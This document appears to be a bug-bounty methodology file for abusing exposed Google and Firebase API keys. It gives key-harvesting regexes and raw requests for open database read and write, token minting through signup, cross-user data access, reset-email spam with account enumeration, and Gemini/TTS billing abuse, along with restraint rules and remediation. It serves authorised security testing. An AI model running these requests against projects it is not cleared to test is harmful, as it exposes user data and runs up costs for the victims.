# Google API Key Abuse — advanced methodology

Per-attack raw requests, success/secure signals, evidence, and remediation for the
battery in SKILL.md. All requests carry `?key=<API_KEY>` (Identity Toolkit, Remote
Config, Gemini, TTS) unless the attack uses `Authorization` headers instead. Key
format: `AIza[0-9A-Za-z\-_]{35}` (39 chars). Derived from FireVault
(github.com/ro-fes/FireVault, MIT) and verified against live Firebase behavior.

## 0. Harvest patterns

Where keys and companion artifacts live, and the regexes that find them:

| Artifact | Pattern / location |
| --- | --- |
| Google API key | `AIza[0-9A-Za-z\-_]{35}` — APK `strings`, JS bundles, `google-services.json`, AndroidManifest `com.google.android.geo.API_KEY`, iOS plists |
| Firebase web config | `apiKey` next to `authDomain`/`projectId`/`appId` in JS — all four together identify the project |
| RTDB URL (classic) | `https://[a-zA-Z0-9\-_]+\.firebaseio\.com` |
| RTDB URL (regional) | `https://[a-zA-Z0-9\-_]+-default-rtdb\.(asia-southeast1\|europe-west1)\.firebasedatabase\.app` |
| Firebase app ID | `1:\d+:android:[a-f0-9]+` (also `:ios:`/`:web:`) — feeds attack K |
| Storage bucket | `gs://[a-zA-Z0-9\-_]+\.appspot\.com`, `https://storage\.googleapis\.com/<bucket>\.appspot\.com` |
| Cloud Functions | `https://<project>-<region>\.cloudfunctions\.net/<fn>` |
| Hosting | `https://<x>\.web\.app`, `https://<x>\.firebaseapp\.com` |
| Admin SDK identity | `firebase-adminsdk-[a-zA-Z0-9]+@<project>\.iam\.gserviceaccount\.com` — if a matching **private key JSON** (`private_key: "-----BEGIN PRIVATE KEY-----"`) is anywhere, stop: that is GCP project takeover, report as its own critical |
| Key-adjacent strings | `google_api_key`, `firebase.*api.*key`, `database.*url`, `storage.*bucket` in resources/config |

APK flow (FireVault's pipeline): `apkeep` (or play-store pull) → `apktool d` →
`strings` over binaries/resources → run the patterns above. XAPK bundles need their
base APK extracted first.

## A. Project identification — recon primitive

```
GET https://identitytoolkit.googleapis.com/v3/relyingparty/getProjectConfig?key=<KEY>
```
- 200 → `projectId`, `projectDisplayName`, `authorizedDomains`, enabled auth providers.
  Everything downstream keys off this.
- 400 `API_KEY_INVALID` → dead key; battery over, record negative.
- Legacy host also works: `https://www.googleapis.com/identitytoolkit/v3/relyingparty/getProjectConfig`.

**Derivations when artifacts are missing:** RTDB host candidates are
`<projectId>-default-rtdb.firebaseio.com`, `<projectId>.firebaseio.com`, and the
regional `<projectId>-default-rtdb.{region}.firebasedatabase.app` hosts; the
`getProjectConfig` response's `bucket`/`domainName` field confirms the classic host.
Firestore project id comes from `projectId` or the RTDB hostname prefix.

## B/C. Realtime Database open read / open write

```
GET  https://<rtdb-host>/.json                       # B — open read
PUT  https://<rtdb-host>/bb_test_<ts>.json           # C — open write
     body: {"test": true, "ts": <epoch>, "note": "bb-huge security test"}
DELETE https://<rtdb-host>/bb_test_<ts>.json         # cleanup, same session
```
- 200 on GET with JSON data = open read (CRITICAL). `{"": ...}` or `{}` still proves the
  rules allow world read — capture whatever tree is visible, but sample only.
- 200 on PUT = open write (CRITICAL). Always DELETE the test node after; never write to
  existing paths. If PUT 401/403 but anonymous auth is enabled, retry as F with `?auth=<idToken>`.
- 401/403 `PERMISSION_DENIED` = rules enforced (secure).

## D/E. Anonymous + email/password signup

```
POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<KEY>
# D: {"returnSecureToken": true}
# E: {"email": "<uuid10>@gmail.com", "password": "TestPassword123!",
#     "returnSecureToken": true}
```
- 200 → `localId`, `idToken`, `refreshToken`, `expiresIn` (HIGH). D minted an anonymous
  identity in the project; E created a real account — if no email verification is
  enforced (check whether the app lets the unverified token act), that is the gap.
- 400 `OPERATION_NOT_ALLOWED` = provider disabled (secure).
- E's account is a test artifact: record the `localId`; do not reuse the token after the
  battery unless actively chaining (F/G).

## F. Authenticated escalation with the minted idToken

```
GET https://<rtdb-host>/.json?auth=<idToken>              # RTDB
GET https://<rtdb-host>/users/.json?auth=<idToken>        # pick real trees
GET https://firestore.googleapis.com/v1/projects/<pid>/databases/(default)/documents/users
    Authorization: Bearer <idToken>                        # Firestore
```
- The question is not "can the anonymous user read" but **what can it reach beyond its
  own record**: other users' profiles, tokens, PII trees. Any cross-user object = F
  confirmed CRITICAL; sample one object as proof, never bulk-dump.

## G. Firestore open access

```
GET  https://firestore.googleapis.com/v1/projects/<pid>/databases/(default)/documents/users
POST .../documents/users?documentId=bb_test_<ts>   body: {"test": {"stringValue":"bb-huge"}}
# (v1beta1 host also works; key may be passed as ?key= or the idToken as Bearer per F)
```
- 200 GET with `documents[]` = open read (CRITICAL). POST 200 = open write (CRITICAL) —
  DELETE `.../documents/users/bb_test_<ts>` after.
- 403 = security rules enforced (secure).

## H/I. sendOobCode — password reset / verification email

```
POST https://identitytoolkit.googleapis.com/v1/accounts:sendOobCode?key=<KEY>
# H: {"requestType": "PASSWORD_RESET", "email": "<target>"}
# I: {"requestType": "VERIFY_EMAIL", "idToken": "<from D/E>"}
```
- H 200 → reset pipeline live (MEDIUM): enables email bombing to arbitrary addresses and,
  when nonexistent addresses return `EMAIL_NOT_FOUND` while real ones return 200, **account
  enumeration**. One email per address, maximum one probe per mailbox — this sends real mail.
- I 200 confirms the verification pipeline (MEDIUM, supporting evidence for E chains).

## J. signInWithIdp probe

```
POST https://identitytoolkit.googleapis.com/v1/accounts:signInWithIdp?key=<KEY>
{"postBody": "id_token=INVALID_TEST_TOKEN&providerId=google.com",
 "requestUri": "http://localhost", "returnIdpCredential": true, "returnSecureToken": true}
```
- 200 would mean broken token validation (escalate immediately — forge-IdP chain).
- 400 `INVALID_IDP_RESPONSE` = endpoint properly validates (secure). Anything else is
  informational only — do not report endpoint accessibility alone.

## K. Remote Config fetch

```
POST https://firebaseremoteconfig.googleapis.com/v1/projects/<projectNumber>/namespaces/firebase:fetch?key=<KEY>
{"appId": "1:<num>:android:<hash>", "appInstanceId": "required_but_unused_value"}
```
- 200 with `state != NO_TEMPLATE` → read the `parameters`/`values`: embedded API keys,
  feature flags, internal hosts, or toggles are the real finding (MEDIUM, higher if
  secrets leak). `state: NO_TEMPLATE` = nothing configured (secure).
- `projectNumber` = middle segment of the app ID.

## L/M. Gemini + Text-to-Speech (billing abuse)

```
POST https://generativelanguage.googleapis.com/v1beta/models/gemini-2.0-flash:generateContent?key=<KEY>
{"contents": [{"parts": [{"text": "Explain how AI works in a few words"}]}]}

POST https://texttospeech.googleapis.com/v1beta1/text:synthesize?key=<KEY>
{"input": {"text": "Security test - API key analysis complete."},
 "voice": {"languageCode": "en-US", "name": "en-US-Wavenet-D"},
 "audioConfig": {"audioEncoding": "MP3"}}
```
- 200 + `candidates[0].content.parts[0].text` (Gemini, HIGH) or base64 `audioContent`
  (TTS, MEDIUM) = billable API spend on the victim's project. One generation is proof;
  never loop for volume — that crosses into abuse/DoS.
- 403 with "API key not valid / has restrictions" = scoped out (secure for this attack;
  still run the rest of the battery).

## Key restrictions nuance

Google key restrictions (HTTP referrers, IP ranges, API bindings) can 403 some attacks
while leaving Identity Toolkit/RTDB working — a restricted key is **not** a dead key.
Retest blocked attacks from the allowed context (browser console on an `authorizedDomains`
origin) before declaring the battery negative. Record which attacks were restriction-
blocked vs rules-secured; only the in-context result counts.

## Evidence per confirmed attack

For each attack that returns unauthorized success: raw HTTP request, raw response, the
key fingerprint (`AIza...<last4>` — full key in bb-huge finding, redacted in external
chats), source artifact where the key was found (file + line), and for B/C/F/G a one-record
data sample. Two-session proof is not required (no victim account needed) — the minted
anonymous/test identity (D/E) is the attacker session; capture its `localId`.

## Severity map

| Attack | Alone | Chained |
| --- | --- | --- |
| B open read | P1 (mass data exposure if user data present) | P1 mass breach |
| C open write | P1–P2 (depends what clients consume) | client compromise / fraud |
| F/G auth'd or open Firestore/RTDB cross-user | P1 | P1 mass breach |
| D/E signup abuse | P2–P3 | P1 via F/G escalation |
| H reset spam / enumeration | P3–P4 | P3 enumeration oracle |
| K remote config | P3 (P2 if secrets inside) | pivot surface |
| L Gemini | P3 financial | billing abuse |
| M TTS | P4 financial | billing abuse |
| A/J | not reportable alone | recon |

## Remediation wording (per attack)

- B/C/F/G: enforce Firestore/RTDB security rules denying unauthenticated and cross-user
  access; test rules with the emulator before deploy.
- D/E: disable unused Identity providers; enforce email verification before any data access.
- H/I: rate-limit sendOobCode per IP/email; return generic responses to prevent enumeration.
- K: mark Remote Config non-public if values are sensitive; rotate any secrets found inside.
- L/M: remove Generative Language/TTS API bindings from the key; apply API + referrer
  restrictions and budget alerts; rotate the key.
- Global: rotate exposed keys, apply HTTP-referrer + API restrictions for public clients.
